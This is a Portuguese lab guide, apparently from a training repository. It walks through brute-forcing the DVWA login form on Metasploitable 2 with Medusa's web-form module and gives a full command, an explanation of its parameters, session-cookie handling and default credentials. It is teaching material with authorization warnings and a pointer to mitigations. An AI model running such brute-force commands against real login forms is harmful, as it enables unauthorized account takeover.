# 03 — Cenário 2: Força Bruta em Formulário Web (DVWA)

> **Aviso:** Execute este cenário apenas em ambiente isolado, próprio e autorizado. Não execute contra sistemas de terceiros. O DVWA é propositalmente vulnerável e **nunca deve ser exposto fora do laboratório**.

## Objetivo

Demonstrar o uso do Medusa contra o formulário de brute force do DVWA (Damn Vulnerable Web Application), configurado em nível de segurança `low`, utilizando o módulo `web-form`.

## Contexto

- **Alvo:** Metasploitable 2 (`<IP_ALVO>`)
- **Serviço:** Apache/DVWA — porta 80/tcp
- **Módulo Medusa:** `web-form` (no Medusa 2.3; verifique com `medusa -d`)
- **Wordlist:** [`../wordlists/senhas_dvwa.txt`](../wordlists/senhas_dvwa.txt)
- **Usuário de teste:** `admin` (credencial DEFAULT do DVWA em laboratório)

## Preparação do DVWA

Antes de executar o teste, prepare a aplicação no navegador:

1. Acesse `http://<IP_ALVO>/dvwa/login.php`.
2. Faça login com as credenciais DEFAULT do laboratório: usuário `admin` e senha `password`.
3. Navegue até **DVWA Security** e defina o nível como **low**; clique em **Submit**.
4. Obtenha o valor do cookie `PHPSESSID` (ferramentas do navegador → Application/Storage → Cookies).
5. Exporte a variável de ambiente no Kali:

```bash
export PHPSESSID=<VALOR_DA_SESSAO>
```

> **Importante:** sem um `PHPSESSID` válido associado a uma sessão autenticada com `security=low`, o DVWA pode redirecionar para `login.php`, gerando falsos positivos.

## Comando esperado

```bash
export ALVO_DVWA=<IP_ALVO>
export PHPSESSID=<VALOR_DA_SESSAO>

medusa -h "$ALVO_DVWA" -u admin -P wordlists/senhas_dvwa.txt -M web-form \
  -m FORM:dvwa/vulnerabilities/brute/ \
  -m 'FORM-DATA:get?username=&password=&Login=Login' \
  -m 'DENY-SIGNAL:Username and/or password incorrect.' \
  -m "CUSTOM-HEADER:Cookie: security=low; PHPSESSID=${PHPSESSID}" \
  -t 4 -F
```

## Detalhes dos parâmetros do módulo `web-form`

| Parâmetro | Valor | Observação |
|---|---|---|
| `FORM` | `dvwa/vulnerabilities/brute/` | Caminho **sem barra inicial**. |
| `FORM-DATA` | `get?username=&password=&Login=Login` | Usa `?` para separar método e campos; `&` separa campos. O 1º campo é o usuário, o 2º a senha, os demais são fixos. |
| `DENY-SIGNAL` | `Username and/or password incorrect.` | Mensagem real retornada pelo DVWA no nível `low`. |
| `CUSTOM-HEADER` | `Cookie: security=low; PHPSESSID=...` | Mantém o nível de segurança e a sessão autenticada. |

> **Nota de compatibilidade:** alguns tutoriais antigos citam o módulo `http-form`. No Medusa 2.3 do Kali, o módulo correto é `web-form`. Verifique com `medusa -d`.

## Script de apoio

O script [`../scripts/ataque_web_dvwa.sh`](../scripts/ataque_web_dvwa.sh) automatiza a execução:

```bash
export ALVO_DVWA=<IP_ALVO>
export PHPSESSID=<VALOR_DA_SESSAO>
chmod +x scripts/ataque_web_dvwa.sh
./scripts/ataque_web_dvwa.sh
```

O script exige `PHPSESSID` definido, valida a wordlist e imprime o comando antes de executar.

## Validação de acesso

Ao identificar uma credencial válida, valide no navegador acessando `http://<IP_ALVO>/dvwa/vulnerabilities/brute/` e testando o login manualmente com a credencial encontrada.

## Evidências (PENDENTE)

Nenhum comando foi executado na criação deste repositório. Preencha após a execução real no laboratório.

| Evidência | Status | Arquivo esperado |
|---|---|---|
| DVWA configurado em `security=low` e sessão ativa | PENDENTE | `images/02-dvwa-preparacao.png` |
| Execução do Medusa com credencial identificada | PENDENTE | `images/02-dvwa-medusa.png` |
| Validação de login no formulário do DVWA | PENDENTE | `images/02-dvwa-validacao.png` |

<!-- CAPTURA: tela do DVWA Security com nível low -->
<!-- CAPTURA: execução do medusa/ataque_web_dvwa.sh mostrando credencial encontrada -->
<!-- CAPTURA: resposta do DVWA indicando login bem-sucedido no formulário Brute Force -->

## Observações

- As credenciais `admin`/`password` são DEFAULT do DVWA em laboratório e devem ser tratadas apenas como contexto didático.
- O DVWA em `low` não possui proteção adequada contra automação; níveis mais altos alteram tokens e comportamentos, exigindo ajustes no comando.
- Consulte [`05-mitigacoes.md`](05-mitigacoes.md) para contramedidas.
